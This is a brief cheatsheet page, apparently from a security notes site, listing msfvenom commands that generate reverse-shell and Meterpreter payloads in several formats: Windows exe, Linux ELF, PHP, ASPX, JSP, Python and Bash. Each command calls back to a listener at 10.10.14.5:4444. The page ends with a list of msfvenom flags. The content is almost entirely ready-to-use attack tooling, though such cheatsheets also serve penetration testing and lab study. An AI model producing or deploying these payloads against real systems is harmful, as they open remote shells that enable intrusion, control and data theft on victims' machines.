---
title: 'MSFVenom Cheatsheet'
description: 'Generating reverse shell payloads for Windows, Linux, PHP, ASPX, JSP, and more'
category: 'Tools'
pubDate: '2026-12-29'
---

## List Payloads

```bash
msfvenom -l payloads
```

## Basic Reverse Shell (Windows)

```bash
msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o shell.exe
```

## Meterpreter Reverse TCP (Windows)

```bash
msfvenom -a x64 --platform windows -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o meter64.exe
```

## x64 Payload (Linux ELF)

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o shell.elf
chmod +x shell.elf
```

## PHP Reverse Shell

```bash
msfvenom -p php/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.php
```

## ASPX Reverse Shell

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f aspx -o shell.aspx
```

## JSP Reverse Shell

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.jsp
```

## Python Payload

```bash
msfvenom -p cmd/unix/reverse_python LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.py
```

## Bash Payload

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.sh
```

## Important Flags

```bash
-a   arch
--platform
-p   payload
LHOST
LPORT
-e   encoder
-i   iterations
-b   bad chars
-f   format
-o   output
```
